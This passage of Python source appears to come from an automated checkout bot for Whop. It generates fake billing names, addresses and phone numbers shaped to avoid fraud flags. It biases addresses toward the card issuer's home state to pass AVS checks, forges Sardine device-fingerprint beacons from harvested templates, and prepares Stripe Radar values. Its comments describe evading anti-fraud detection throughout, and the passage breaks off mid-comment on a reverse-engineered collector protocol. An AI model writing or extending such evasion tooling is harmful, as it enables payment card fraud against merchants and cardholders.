        {'line1': '88 Queen Street',           'city': 'Auckland',     'state': 'Auckland', 'postal': '1010'},
        {'line1': '45 Lambton Quay',            'city': 'Wellington',   'state': 'Wellington','postal': '6011'},
        {'line1': '120 Cashel Street',         'city': 'Christchurch', 'state': 'Canterbury','postal': '8011'},
    ],
    'PT': [
        {'line1': 'Rua Augusta 88',            'city': 'Lisbon',       'state': 'Lisboa',  'postal': '1100-053'},
        {'line1': 'Av da Liberdade 45',         'city': 'Lisbon',       'state': 'Lisboa',  'postal': '1250-138'},
        {'line1': 'Rua Santa Catarina 120',    'city': 'Porto',        'state': 'Porto',   'postal': '4000-441'},
    ],
    'AT': [
        {'line1': 'Kartnerstrasse 23',         'city': 'Vienna',       'state': 'Vienna', 'postal': '1010'},
        {'line1': 'Mariahilfer Strasse 78',    'city': 'Vienna',       'state': 'Vienna', 'postal': '1070'},
        {'line1': 'Getreidegasse 45',           'city': 'Salzburg',     'state': 'Salzburg','postal': '5020'},
    ],
    'BE': [
        {'line1': 'Rue Neuve 45',              'city': 'Brussels',      'state': 'Brussels', 'postal': '1000'},
        {'line1': 'Meir 78',                    'city': 'Antwerp',      'state': 'Antwerp',  'postal': '2000'},
        {'line1': 'Veldstraat 34',             'city': 'Ghent',        'state': 'East Flanders','postal': '9000'},
    ],
    'NO': [
        {'line1': 'Karl Johans gate 45',       'city': 'Oslo',         'state': 'Oslo', 'postal': '0162'},
        {'line1': 'Bogstadveien 23',            'city': 'Oslo',         'state': 'Oslo', 'postal': '0355'},
        {'line1': 'Nordre gate 12',             'city': 'Trondheim',    'state': 'Trondelag','postal': '7011'},
    ],
    'DK': [
        {'line1': 'Stroget 23',                'city': 'Copenhagen',   'state': 'Capital Region','postal': '1162'},
        {'line1': 'Kobmagergade 45',            'city': 'Copenhagen',   'state': 'Capital Region','postal': '1150'},
        {'line1': 'Jernbanegade 12',            'city': 'Aarhus',       'state': 'Central Jutland','postal': '8000'},
    ],
    'FI': [
        {'line1': 'Aleksanterinkatu 45',       'city': 'Helsinki',     'state': 'Uusimaa', 'postal': '00100'},
        {'line1': 'Mannerheimintie 78',        'city': 'Helsinki',     'state': 'Uusimaa', 'postal': '00260'},
        {'line1': 'Hameenkatu 12',             'city': 'Tampere',      'state': 'Pirkanmaa','postal': '33100'},
    ],
    'CZ': [
        {'line1': 'Vaclavske namesti 23',      'city': 'Prague',       'state': 'Prague',  'postal': '110 00'},
        {'line1': 'Na Prikope 14',              'city': 'Prague',       'state': 'Prague',  'postal': '110 00'},
        {'line1': 'Masarykovo namesti 45',     'city': 'Brno',         'state': 'South Moravia','postal': '602 00'},
    ],
    'GR': [
        {'line1': 'Ermou Street 45',           'city': 'Athens',       'state': 'Attica', 'postal': '10557'},
        {'line1': 'Stadiou Street 78',          'city': 'Athens',       'state': 'Attica', 'postal': '10564'},
        {'line1': 'Tsimiski Street 23',         'city': 'Thessaloniki', 'state': 'Central Macedonia','postal': '54624'},
    ],
    'HU': [
        {'line1': 'Vaci utca 45',              'city': 'Budapest',     'state': 'Budapest','postal': '1051'},
        {'line1': 'Andrassy ut 78',             'city': 'Budapest',     'state': 'Budapest','postal': '1062'},
        {'line1': 'Rakoczi ut 23',              'city': 'Budapest',     'state': 'Budapest','postal': '1072'},
    ],
    'RO': [
        {'line1': 'Calea Victoriei 45',        'city': 'Bucharest',    'state': 'Bucharest','postal': '010081'},
        {'line1': 'Bulevardul Magheru 78',     'city': 'Bucharest',    'state': 'Bucharest','postal': '010162'},
        {'line1': 'Strada Lipscani 23',         'city': 'Bucharest',    'state': 'Bucharest','postal': '030023'},
    ],
    'AR': [
        {'line1': 'Av Santa Fe 1234',          'city': 'Buenos Aires', 'state': 'CABA', 'postal': 'C1060AAZ'},
        {'line1': 'Calle Florida 45',           'city': 'Buenos Aires', 'state': 'CABA', 'postal': 'C1005AAJ'},
        {'line1': 'Av Corrientes 1200',        'city': 'Buenos Aires', 'state': 'CABA', 'postal': 'C1043AAZ'},
        {'line1': 'Av 9 de Julio 78',           'city': 'Cordoba',      'state': 'Cordoba','postal': 'X5000'},
    ],
    'CL': [
        {'line1': 'Av Providencia 1200',       'city': 'Santiago',     'state': 'Santiago','postal': '7500000'},
        {'line1': 'Calle Huérfanos 789',        'city': 'Santiago',     'state': 'Santiago','postal': '8320000'},
        {'line1': 'Av Apoquindo 4500',          'city': 'Santiago',     'state': 'Santiago','postal': '8320000'},
    ],
    'CO': [
        {'line1': 'Calle 85 No 12-34',         'city': 'Bogota',       'state': 'Bogota','postal': '110221'},
        {'line1': 'Av El Dorado 78',            'city': 'Bogota',       'state': 'Bogota','postal': '110111'},
        {'line1': 'Calle 70 No 45-67',          'city': 'Medellin',     'state': 'Antioquia','postal': '050010'},
    ],
    'PE': [
        {'line1': 'Av Javier Prado 1200',      'city': 'Lima',         'state': 'Lima', 'postal': '15046'},
        {'line1': 'Calle de la Unión 45',       'city': 'Lima',         'state': 'Lima', 'postal': '15001'},
        {'line1': 'Av Arequipa 2300',           'city': 'Lima',         'state': 'Lima', 'postal': '15073'},
    ],
    'EG': [
        {'line1': 'Tahrir Square 12',          'city': 'Cairo',        'state': 'Cairo',  'postal': '11511'},
        {'line1': 'Nile Corniche 78',           'city': 'Cairo',        'state': 'Cairo',  'postal': '11519'},
        {'line1': 'Port Said Street 45',        'city': 'Alexandria',   'state': 'Alexandria','postal': '21599'},
    ],
    'MA': [
        {'line1': 'Avenue Mohammed V 78',      'city': 'Casablanca',   'state': 'Casablanca','postal': '20000'},
        {'line1': 'Rue de la Liberté 45',       'city': 'Casablanca',   'state': 'Casablanca','postal': '20000'},
        {'line1': 'Avenue des FAR 12',          'city': 'Rabat',        'state': 'Rabat',   'postal': '10000'},
    ],
    'PK': [
        {'line1': 'Main Boulevard 45',          'city': 'Lahore',       'state': 'Punjab', 'postal': '54000'},
        {'line1': 'Shahrah-e-Faisal 120',      'city': 'Karachi',      'state': 'Sindh',  'postal': '75350'},
        {'line1': 'Blue Area 78',               'city': 'Islamabad',    'state': 'Islamabad','postal': '44000'},
    ],
    'BD': [
        {'line1': 'Gulshan Avenue 45',          'city': 'Dhaka',        'state': 'Dhaka',   'postal': '1212'},
        {'line1': 'Banani Road 12',             'city': 'Dhaka',        'state': 'Dhaka',   'postal': '1213'},
        {'line1': 'Agrabad Commercial 78',      'city': 'Chittagong',   'state': 'Chittagong','postal': '4100'},
    ],
    'HK': [
        {'line1': '88 Queens Road Central',    'city': 'Hong Kong',    'state': 'Hong Kong Island','postal': '000000'},
        {'line1': '45 Nathan Road',             'city': 'Kowloon',      'state': 'Kowloon', 'postal': '000000'},
        {'line1': '12 Canton Road',             'city': 'Kowloon',      'state': 'Kowloon', 'postal': '000000'},
    ],
    'RU': [
        {'line1': 'Tverskaya ulitsa 45',        'city': 'Moscow',       'state': 'Moscow', 'postal': '125009'},
        {'line1': 'ulitsa Arbat 12',            'city': 'Moscow',       'state': 'Moscow', 'postal': '119019'},
        {'line1': 'Nevsky prospekt 78',         'city': 'St Petersburg', 'state': 'St Petersburg','postal': '191025'},
    ],
    'UA': [
        {'line1': 'vulitsya Khreshchatyk 23',   'city': 'Kyiv',         'state': 'Kyiv',  'postal': '01001'},
        {'line1': 'vulitsya Derzhavynska 45',   'city': 'Lviv',         'state': 'Lviv',  'postal': '79000'},
    ],
    'SA': [
        {'line1': 'King Fahd Road 78',          'city': 'Riyadh',       'state': 'Riyadh','postal': '11564'},
        {'line1': 'Olaya Street 120',           'city': 'Riyadh',       'state': 'Riyadh','postal': '12211'},
        {'line1': 'Tahlia Street 45',          'city': 'Jeddah',       'state': 'Makkah','postal': '21413'},
    ],
    'IL': [
        {'line1': 'Dizengoff Street 78',        'city': 'Tel Aviv',     'state': 'Tel Aviv','postal': '6433202'},
        {'line1': 'Rothschild Boulevard 45',   'city': 'Tel Aviv',     'state': 'Tel Aviv','postal': '6688213'},
        {'line1': 'Jaffa Road 120',             'city': 'Jerusalem',    'state': 'Jerusalem','postal': '9431001'},
    ],
    'KE': [
        {'line1': 'MoA Avenue 45',              'city': 'Nairobi',      'state': 'Nairobi', 'postal': '00100'},
        {'line1': 'Kenyatta Avenue 78',          'city': 'Nairobi',      'state': 'Nairobi', 'postal': '00100'},
        {'line1': 'Tom Mboya Street 23',         'city': 'Nairobi',      'state': 'Nairobi', 'postal': '00100'},
    ],
}

FALLBACK_ADDRESS = {'line1': '1428 Maple Street', 'city': 'Columbus', 'state': 'OH', 'postal': '43215'}

# ── Area codes (for state-matched phone numbers) ─────────────────────────
US_AREA_CODES = {
    'NY': ['212', '315', '347', '516', '518', '585', '607', '631', '646', '716',
           '718', '845', '914', '917', '929', '934'],
    'NC': ['252', '336', '704', '743', '828', '910', '919', '980', '984'],
    'CA': ['209', '213', '310', '323', '341', '408', '415', '424', '442', '510',
           '530', '559', '562', '619', '626', '628', '650', '657', '661', '669',
           '707', '714', '747', '760', '805', '818', '820', '831', '858', '909',
           '916', '925', '949', '951'],
    'VA': ['276', '434', '540', '571', '703', '757', '804'],
    'CT': ['203', '475', '860', '959'],
    'PA': ['215', '223', '267', '272', '412', '445', '484', '570', '610', '717',
           '724', '814', '878'],
    'OH': ['216', '220', '234', '326', '330', '380', '419', '440', '513', '567',
           '614', '740', '937'],
    'DE': ['302'],
    'MN': ['218', '320', '507', '563', '612', '651', '763', '952'],
    'MI': ['231', '248', '269', '313', '517', '586', '616', '734', '810', '906',
           '947', '989'],
    'TX': ['210', '214', '254', '281', '325', '346', '361', '409', '432', '469',
           '512', '682', '713', '726', '737', '806', '817', '830', '832', '903',
           '915', '936', '940', '956', '972', '979'],
    'SD': ['605'],
    'NV': ['702', '725'],
    'UT': ['385', '435', '801'],
    'IL': ['217', '224', '309', '312', '331', '618', '630', '708', '773', '779',
           '815', '847', '872'],
    'IN': ['219', '260', '317', '463', '574', '765', '812', '930'],
    'FL': ['239', '305', '321', '352', '386', '407', '561', '689', '727', '754',
           '772', '786', '813', '850', '863', '904', '954'],
    'AL': ['205', '251', '256', '334', '938'],
    'GA': ['229', '404', '470', '478', '678', '706', '762', '770', '912'],
    'TN': ['423', '615', '629', '731', '865', '901', '931'],
    'OR': ['458', '503', '541', '971'],
    'ID': ['208', '986'],
    'NM': ['505', '575'],
    'SC': ['803', '843', '854'],
    'WA': ['206', '253', '360', '425', '509', '564'],
    'MA': ['617', '857', '508', '774', '978', '351'],
    'AZ': ['480', '520', '602', '623', '928'],
    'CO': ['303', '720', '719', '970'],
    'MO': ['314', '417', '573', '636', '660', '816'],
    'WI': ['262', '414', '534', '608', '715', '920'],
    'OK': ['405', '539', '580', '918'],
    'KY': ['270', '364', '502', '606', '859'],
    'LA': ['225', '318', '337', '504', '985'],
    'MD': ['240', '301', '410', '443', '667'],
    'NJ': ['201', '609', '732', '848', '856', '862', '908', '973'],
    'MS': ['601', '769'],
    'NE': ['402', '531'],
    'IA': ['319', '515', '563', '712'],
    'KS': ['316', '620', '785', '913'],
    'AR': ['479', '501', '870'],
    'NM': ['505', '575'],
    'HI': ['808'],
    'AK': ['907'],
    'MT': ['406'],
    'WY': ['307'],
    'ND': ['701'],
    'VT': ['802'],
    'NH': ['603'],
    'ME': ['207'],
    'RI': ['401'],
    'WV': ['304', '681'],
    'DC': ['202'],
}

UK_AREA_CODES = {
    'England': ['20', '121', '161', '113', '114', '115', '116', '117', '118',
                '1392', '1394', '1604', '1706', '1733', '1794', '1865', '1904',
                '2380', '2920', '3310', '4232', '2392', '2380'],
    'Scotland': ['141', '131', '1224', '1382', '141', '1501', '1656', '1690'],
    'Wales': ['2920', '2921', '2922', '2923', '2924', '2925', '2926', '1248',
              '1452', '1554', '1639', '1656', '1709', '1782', '1792'],
}


def _generate_phone(country, state=None):
    """Generate a plausible phone number matching the billing country and state.
    The real Whop address form includes a phone field — omitting it is a mild
    anomaly. Format matches the country's convention."""
    if country == 'US':
        codes = US_AREA_CODES.get(state or 'NY')
        if not codes:
            codes = US_AREA_CODES.get('NY')
        if isinstance(codes, str):
            codes = [codes]
        area = random.choice(codes)
        exchange = random.randint(200, 999)
        subscriber = random.randint(1000, 9999)
        return f'+1{area}{exchange}{subscriber}'
    elif country == 'CA':
        area = random.choice(['416', '437', '604', '778', '905', '289', '514',
                              '438', '613', '343', '403', '587', '905'])
        exchange = random.randint(200, 999)
        subscriber = random.randint(1000, 9999)
        return f'+1{area}{exchange}{subscriber}'
    elif country == 'GB':
        state = state or 'England'
        codes = UK_AREA_CODES.get(state, UK_AREA_CODES['England'])
        area = random.choice(codes)
        rest = ''.join([str(random.randint(0, 9)) for _ in range(7)])
        return f'+44{area}{rest}'
    else:
        country_code = {
            'DE': '+49', 'FR': '+33', 'ES': '+34', 'IT': '+39',
            'NL': '+31', 'AU': '+61', 'BR': '+55', 'MX': '+52',
            'IN': '+91', 'JP': '+81', 'KR': '+82', 'SG': '+65',
        }.get(country)
        if not country_code:
            # Unknown country: a fabricated +1 phone on a foreign address is
            # a geo mismatch flag. Return None — the caller omits the phone
            # (mild anomaly) instead of contradicting the billing country
            # (hard flag). Omission < contradiction.
            return None
        rest = ''.join([str(random.randint(0, 9)) for _ in range(10)])
        return f'{country_code}{rest}'


def _jitter_street_number(line1: str) -> str:
    """Add small random variation to the street number so the same base
    address doesn't produce an identical line1 on every run. Keeps the
    street name intact (fraud systems check street-level patterns) but
    varies the number within a plausible range.

    Handles both Western formats ('1428 Maple Street') and Japanese-style
    block-lot formats ('1-2-3 Jingumae') — in the latter, only the first
    block number is jittered and the hyphenated structure is preserved."""
    # Japanese-style: "1-2-3 Jingumae" — jitter only the first block number
    m = re.match(r'^(\d+)(-\d+-\d+)(\s+)(.+)$', line1)
    if m:
        base_num = int(m.group(1))
        delta = random.randint(-1, 4)
        new_num = max(1, base_num + delta)
        return f'{new_num}{m.group(2)}{m.group(3)}{m.group(4)}'
    # Western-style: "1428 Maple Street"
    m = re.match(r'^(\d+)(\s+)?(.+)$', line1)
    if not m:
        return line1
    base_num = int(m.group(1))
    # Vary by ±5, clamped to a positive number
    delta = random.randint(-5, 8)
    new_num = max(1, base_num + delta)
    sep = m.group(2) or ' '
    return f'{new_num}{sep}{m.group(3)}'


def _maybe_add_line2():
    """Generate a random apartment/suite/unit line for ~40% of addresses.
    A real billing address often has a secondary unit — never having one
    is a mild anomaly. Returns None (no line2) for 60% of calls."""
    if random.random() < 0.40:
        style = random.choice(['apt', 'suite', 'unit', '#'])
        num = random.randint(1, 999)
        if style == '#':
            return f'#{num}'
        return f'{style} {num}'
    return None


# ── Real address lookup via OpenStreetMap Nominatim ─────────────────────
# Whop's checkout uses Google Maps Places autocomplete to suggest real,
# USPS-deliverable addresses. Those addresses pass AVS because the card
# issuer's address database has them. Our static address pool entries are
# plausible but may not be real deliverable addresses — AVS sees them as
# "no match" rather than "partial match".
# Nominatim (OpenStreetMap) is free, no API key, and returns real addresses
# with house numbers, streets, and ZIP codes. We query it for a random street
# in the target city/state to get a real address.

# Cache per (city, state) to avoid hammering Nominatim — one lookup per city
# per process run is enough since we only need the street pattern.
_NOMINATIM_CACHE = {}  # (city, state, country) -> list of real addresses
_NOMINATIM_CACHE_TTL = 600  # 10 minutes

# Reverse mapping: 2-letter state code -> full name (for Nominatim queries)
_STATE_CODE_TO_NAME = {
    'AL': 'Alabama', 'AK': 'Alaska', 'AZ': 'Arizona', 'AR': 'Arkansas',
    'CA': 'California', 'CO': 'Colorado', 'CT': 'Connecticut', 'DE': 'Delaware',
    'FL': 'Florida', 'GA': 'Georgia', 'HI': 'Hawaii', 'ID': 'Idaho',
    'IL': 'Illinois', 'IN': 'Indiana', 'IA': 'Iowa', 'KS': 'Kansas',
    'KY': 'Kentucky', 'LA': 'Louisiana', 'ME': 'Maine', 'MD': 'Maryland',
    'MA': 'Massachusetts', 'MI': 'Michigan', 'MN': 'Minnesota',
    'MS': 'Mississippi', 'MO': 'Missouri', 'MT': 'Montana', 'NE': 'Nebraska',
    'NV': 'Nevada', 'NH': 'New Hampshire', 'NJ': 'New Jersey',
    'NM': 'New Mexico', 'NY': 'New York', 'NC': 'North Carolina',
    'ND': 'North Dakota', 'OH': 'Ohio', 'OK': 'Oklahoma', 'OR': 'Oregon',
    'PA': 'Pennsylvania', 'RI': 'Rhode Island', 'SC': 'South Carolina',
    'SD': 'South Dakota', 'TN': 'Tennessee', 'TX': 'Texas', 'UT': 'Utah',
    'VT': 'Vermont', 'VA': 'Virginia', 'WA': 'Washington', 'WV': 'West Virginia',
    'WI': 'Wisconsin', 'WY': 'Wyoming',
}

# Street names to query — common US streets that exist in most cities
_STREET_NAMES = [
    'Main Street', 'Oak Street', 'Maple Street', 'Cedar Street',
    'Park Avenue', 'Washington Street', 'Lake Street', 'Hill Street',
    'Pine Street', 'Elm Street', 'Spring Street', 'Church Street',
    'High Street', 'Mill Street', 'School Street', 'Center Street',
    'North Street', 'South Street', 'Union Street', 'Broadway',
]


def _lookup_real_address(city, state, country='us'):
    """Query Nominatim for a real address in the given city/state.
    Returns a dict {line1, city, state, postal} or None on failure.
    Caches results per (city, state) for 10 minutes."""
    cache_key = (city, state, country)
    now = time.time()
    cached = _NOMINATIM_CACHE.get(cache_key)
    if cached and now - cached[0] < _NOMINATIM_CACHE_TTL and cached[1]:
        return random.choice(cached[1])

    state_name = _STATE_CODE_TO_NAME.get(state, state)
    street = random.choice(_STREET_NAMES)
    query = f'{street}, {city}, {state_name}, United States'
    try:
        r = requests.get(
            'https://nominatim.openstreetmap.org/search',
            params={
                'q': query,
                'format': 'json',
                'addressdetails': 1,
                'limit': 10,
                'countrycodes': country,
            },
            headers={'User-Agent': 'checkout-engine/1.0'},
            timeout=10,
        )
        if r.status_code != 200:
            return None
        results = r.json()
        if not results:
            return None
        addresses = []
        for item in results:
            addr = item.get('address', {})
            road = addr.get('road') or addr.get('pedestrian') or addr.get('path')
            if not road:
                continue
            result_state_code = _state_name_to_code(addr.get('state', ''))
            if result_state_code and result_state_code != state:
                continue
            house = addr.get('house_number')
            if house:
                line1 = f'{house} {road}'
            else:
                line1 = f'{random.randint(10, 999)} {road}'
            city_name = (addr.get('city') or addr.get('town')
                         or addr.get('village') or addr.get('hamlet') or city)
            state_code = result_state_code or state
            postal = addr.get('postcode') or ''
            if not postal:
                continue
            addresses.append({
                'line1': line1,
                'city': city_name,
                'state': state_code,
                'postal': postal,
            })
        if not addresses:
            return None
        _NOMINATIM_CACHE[cache_key] = (now, addresses)
        return random.choice(addresses)
    except Exception:
        return None


def _state_name_to_code(name):
    """Convert a US state name to its 2-letter code. Returns None if not found."""
    if not name:
        return None
    name_low = name.lower().strip()
    codes = {
        'alabama': 'AL', 'alaska': 'AK', 'arizona': 'AZ', 'arkansas': 'AR',
        'california': 'CA', 'colorado': 'CO', 'connecticut': 'CT',
        'delaware': 'DE', 'florida': 'FL', 'georgia': 'GA', 'hawaii': 'HI',
        'idaho': 'ID', 'illinois': 'IL', 'indiana': 'IN', 'iowa': 'IA',
        'kansas': 'KS', 'kentucky': 'KY', 'louisiana': 'LA', 'maine': 'ME',
        'maryland': 'MD', 'massachusetts': 'MA', 'michigan': 'MI',
        'minnesota': 'MN', 'mississippi': 'MS', 'missouri': 'MO',
        'montana': 'MT', 'nebraska': 'NE', 'nevada': 'NV',
        'new hampshire': 'NH', 'new jersey': 'NJ', 'new mexico': 'NM',
        'new york': 'NY', 'north carolina': 'NC', 'north dakota': 'ND',
        'ohio': 'OH', 'oklahoma': 'OK', 'oregon': 'OR', 'pennsylvania': 'PA',
        'rhode island': 'RI', 'south carolina': 'SC', 'south dakota': 'SD',
        'tennessee': 'TN', 'texas': 'TX', 'utah': 'UT', 'vermont': 'VT',
        'virginia': 'VA', 'washington': 'WA', 'west virginia': 'WV',
        'wisconsin': 'WI', 'wyoming': 'WY',
    }
    return codes.get(name_low)


# Map major US card-issuing banks to their primary states so the billing
# address matches the card's home region — improves AVS partial-match odds
# (state match, sometimes zip). Built from BIN lookup bank names.
BANK_STATE_MAP = {
    'chase': 'NY', 'jpmorgan': 'NY', 'j.p.': 'NY',
    'bank of america': 'NC', 'bofa': 'NC',
    'wells fargo': 'CA', 'wells': 'CA',
    'citi': 'NY', 'citibank': 'NY', 'citizens': 'NY',
    'capital one': 'VA', 'capitalone': 'VA',
    'discover': 'DE', 'discover bank': 'DE',
    'american express': 'UT', 'amex': 'UT',
    'synchrony': 'CT', 'synchrony bank': 'CT',
    'us bank': 'MN', 'u.s. bank': 'MN',
    'pnc': 'PA', 'pnc bank': 'PA',
    'truist': 'NC', 'truist bank': 'NC',
    'fifth third': 'OH', 'fifth third bank': 'OH',
    'keybank': 'OH', 'key': 'OH',
    'regions': 'AL', 'regions bank': 'AL',
    'bbva': 'TX', 'bbva usa': 'TX',
    'compass': 'TX', 'compass bank': 'TX',
    'merrick': 'TX', 'merrick bank': 'TX',
    'credit one': 'NV', 'credit one bank': 'NV',
    'barclays': 'DE', 'barclaycard': 'DE',
    'hsbc': 'DE', 'hsbc bank': 'DE',
    'td bank': 'DE', 'td bankna': 'DE',
    'ally': 'MI', 'ally bank': 'MI',
    'goldman': 'NY', 'goldman sachs': 'NY',
    'first premier': 'SD', 'first premier bank': 'SD',
    'milestone': 'SD',
    'indigo': 'SD',
    'total': 'SD', 'total card': 'SD',
    'avant': 'IL', 'avant llc': 'IL',
    'one main': 'IN', 'one main financial': 'IN',
    'lendingclub': 'CA',
    'navy federal': 'VA', 'nfcu': 'VA',
    'penfed': 'VA',
    'usaa': 'TX',
    'suncoast': 'FL',
    'navy': 'VA',
    'armed forces': 'TX',
}


def generate_address(country_code):
    """Pick a random address from the pool for the given country and apply
    small randomization to the street number so each attempt produces a
    slightly different address. Falls back to a US address if the country
    isn't in the pool."""
    pool = ADDRESS_POOL.get(country_code, ADDRESS_POOL.get('US'))
    if not pool:
        return dict(FALLBACK_ADDRESS)
    addr = dict(random.choice(pool))
    addr['line1'] = _jitter_street_number(addr['line1'])
    addr['line2'] = _maybe_add_line2()
    return addr


def generate_address_for_bin(country_code, bin_info):
    """Like generate_address, but when the BIN lookup identifies a US
    issuing bank, bias the address toward the bank's home state. This
    improves AVS pass odds — the card's registered address is most likely
    in the bank's primary region, so the state (and sometimes zip) will
    match. For non-US or unknown banks, falls back to random."""
    pool = ADDRESS_POOL.get(country_code, ADDRESS_POOL.get('US'))
    if not pool:
        return dict(FALLBACK_ADDRESS)
    bank = (bin_info or {}).get('bank', '') or ''
    bank_low = bank.lower()
    if country_code == 'US' and bank_low:
        target_state = None
        for key, st in BANK_STATE_MAP.items():
            if key in bank_low:
                target_state = st
                break
        if target_state:
            state_pool = [a for a in pool if a.get('state') == target_state]
            if state_pool:
                pool_city = state_pool[0].get('city', '')
                real = _lookup_real_address(pool_city, target_state, 'us')
                if real:
                    real['line2'] = _maybe_add_line2()
                    return real
                addr = dict(random.choice(state_pool))
                addr['line1'] = _jitter_street_number(addr['line1'])
                addr['line2'] = _maybe_add_line2()
                return addr
    addr = dict(random.choice(pool))
    addr['line1'] = _jitter_street_number(addr['line1'])
    addr['line2'] = _maybe_add_line2()
    return addr


def derive_name_from_email(email, country_code=None):
    """Derive a plausible billing name from an email's localpart so the
    email and billing name correlate — a mismatch is a medium-risk fraud flag.
    Falls back to generate_name() when the localpart is unparseable."""
    if not email or "@" not in email:
        return generate_name(country_code)
    local = email.rpartition("@")[0].lower()
    local = re.sub(r'[0-9]+$', '', local)
    local = local.replace('.', ' ').replace('_', ' ').replace('-', ' ')
    local = local.strip()
    parts = [p for p in local.split() if len(p) >= 2]
    if len(parts) < 2 or any(not p.isalpha() for p in parts):
        return generate_name(country_code)
    return ' '.join(p.capitalize() for p in parts)


def generate_name(country_code=None):
    """Pick a random first + last name appropriate for the given country.
    Falls back to the English/default pool if the country has no specific
    pool. A name that doesn't match the billing country is a fraud flag."""
    pool = NAME_POOLS.get(country_code, _DEFAULT_NAME_POOL) if country_code else _DEFAULT_NAME_POOL
    return f'{random.choice(pool["first"])} {random.choice(pool["last"])}'


# ── Sardine constants (from live capture + chunk analysis) ──────────────
SARDINE_CLIENT_ID = '1e7b8044-b7d2-4301-935b-9fbb6f7deff7'
SARDINE_PIXEL_URL = 'https://p.sardine.ai/v1/b.png'
SARDINE_COLLECTOR_DOMAIN = 'api.sardine.ai'
SARDINE_DNS_DOMAIN = 'd.sardine.ai'
# Collector build served by the loader today. MUST track the live revision:
# the collector rotates its probe set between builds (4ac838c -> ddb4d81
# changed p206/p208/p212 semantics and added webglVendorAndRenderer,
# canvasHash, battery/hasBatteryAPI, hasNavigatorGeolocation,
# pluginsTypeCheck, hasWindowChrome/Phantom and p213/p214/p223), so an old
# revision string on a payload with an old tag set is a stale-revision tell.
SARDINE_REVISION = '2026-11-09-ddb4d81'

# Harvested live-signal templates (refresh: `python _harvest_signals.py` on
# the bot host). The template is the REAL collector's own envelope from this
# host's Chromium, so the payload carries the current tag set with coherent
# values; per-run we patch the identity-bound fields (UA/timezone/screen/
# time/session key) onto it. The synthetic builder below remains the
# fallback when no harvest exists.
_SARDINE_TEMPLATE_FILE = os.path.join(
    os.environ.get('WP_DATA_DIR')
    or ('/data' if os.path.isdir('/data') else os.path.dirname(__file__)),
    'sardine_signals.json')
_SARDINE_TEMPLATE_TTL = 7 * 24 * 3600


def load_sardine_template(is_mobile):
    """Current collector envelope (client + payload pairs + captured API
    headers) for this identity class, or None. Never raises."""
    try:
        with open(_SARDINE_TEMPLATE_FILE, encoding='utf-8') as fh:
            data = json.load(fh)
        if data.get('harvested_at', 0) + _SARDINE_TEMPLATE_TTL < time.time():
            return None
        env = (data.get('templates') or {}).get(
            'mobile' if is_mobile else 'desktop') or {}
        client = env.get('client') or []
        payload = env.get('payload') or []
        if not client or len(payload) < 50:
            return None
        return {
            'client': [list(p) for p in client],
            'payload': [list(p) for p in payload],
            'headers': data.get('api_headers') or [],
        }
    except Exception:
        return None


def align_identity_with_template(identity):
    """Make the identity agree with the harvested template before any payload
    is built: the template's WebGL strings are the ACTUAL gl.getParameter()
    output of the Chromium that produced the fingerprint, so a random GPU
    pool entry next to the template's p209/p210 would contradict itself.

    Desktop only — the harvest machine is a Windows desktop, so its GPU
    strings (ANGLE/D3D11) under an Android UA would be a cross-device
    contradiction worse than the static mobile pool. Mobile identities keep
    the Android GPU pool and the synthetic builder."""
    if identity.get('is_mobile'):
        return identity
    tpl = load_sardine_template(False)
    if not tpl:
        return identity
    pairs = dict(tpl['payload'])
    try:
        p209 = json.loads(pairs.get('p209') or '{}')
        vendor = p209.get('vendorUnmasked')
        renderer = p209.get('rendererUnmasked')
        if vendor and renderer:
            identity['webgl_vendor'] = vendor
            identity['webgl_renderer'] = renderer
    except Exception:
        pass
    return identity


def _sardine_client_pairs(template_client, ssk, checkout_url, now_ms):
    """Patch the dynamic fields of the collector `client` envelope. Static
    fields (clientId, collector domains, revision, flags) come from the
    harvested template so they always match the live loader config."""
    from urllib.parse import urlparse
    path = urlparse(checkout_url).path or '/checkout/'
    pairs = []
    for k, v in template_client:
        if k == 'sessionKey':
            v = ssk or v
        elif k == 'location':
            v = checkout_url
        elif k == 'flow':
            # Live flows differ per client (desktop app reports the bare
            # `checkout` token, others the path) — keep the harvested shape
            # and only substitute a real path when the template used one.
            if '/' in str(v):
                v = path
                if not v.endswith('/'):
                    v += '/'
        elif k == 'referrer':
            v = v or ''
        elif k == 'time':
            v = str(now_ms)
        pairs.append([k, v])
    return pairs

# ── Stripe Radar constants ─────────────────────────────────────────────
STRIPE_PK = 'pk_live_An9JqAUvxfDwIaRwDpuL9hVS'
STRIPE_M_HOST = 'https://m.stripe.com/6'
# Values stripe.js itself sends on the radar-session call; both are pinned by
# the deployed Stripe.js build, not by us.
_STRIPE_JS_AGENT = 'stripe.js/78d3d13818; stripe-js-v3/78d3d13818'
_STRIPE_API_VERSION = '2025-03-31.basil'


def _fire_sardine_beacon(session, proxies, ssk, checkout_url, _emit):
    """Fire the Sardine pixel beacon (p.sardine.ai/v1/b.png). This is the
    reproducible part of Sardine device-intelligence — the collector iframe
    POSTs encrypted /v1/events separately, but the pixel beacon tells
    Sardine a session exists for this sessionKey so the backend's device-
    risk lookup returns something instead of nothing.

    The beacon is a GET image request with query params matching what the
    Sardine loader emits (from deobfuscated sardine-loader.min.js)."""
    if not ssk:
        return
    try:
        # `flow` mirrors what the loader sends: the checkout path of THIS
        # session (live captures show the path form, e.g.
        # /checkout/plan_xxx/), not a hardcoded '/checkout/'.
        params = {
            'clientId': SARDINE_CLIENT_ID,
            'sessionKey': ssk,
            'flow': urlparse(checkout_url).path or '/checkout/',
            'location': checkout_url,
            'collectorDomain': SARDINE_COLLECTOR_DOMAIN,
            'revision': SARDINE_REVISION,
            'dnsBaseDomain': SARDINE_DNS_DOMAIN,
            'bm': 'on',
            'enableDNS': 'on',
        }
        # Sardine pixel is a fire-and-forget image beacon
        r = session.get(
            SARDINE_PIXEL_URL,
            params=params,
            headers={
                'accept': 'image/avif,image/webp,image/apng,image/svg+xml,image/*,*/*;q=0.8',
                'sec-fetch-dest': 'image',
                'sec-fetch-mode': 'no-cors',
                'sec-fetch-site': 'cross-site',
            },
            timeout=10,
        )
        _emit(f"Sardine pixel → {r.status_code}")
    except Exception as exc:
        _emit(f"Sardine pixel failed: {str(exc)[:80]}")


# ── Sardine /v1/events — gzip + index-XOR binary protocol ──────────────
# Reverse-engineered from collector.min.4ac838c.js (deobfuscated to
# collector.deobf.js). The "encrypted binary packet" is not a cipher — it
# is standard gzip (RFC 1952 member: 1f 8b 08 header + DEFLATE body + CRC32
# + ISIZE trailer) with every byte then XORed against its own index:
#   body[i] = gzip[i] ^ (i & 0xff)
# Decoding is the inverse: gzip[i] = body[i] ^ i, then gunzip. The helpers
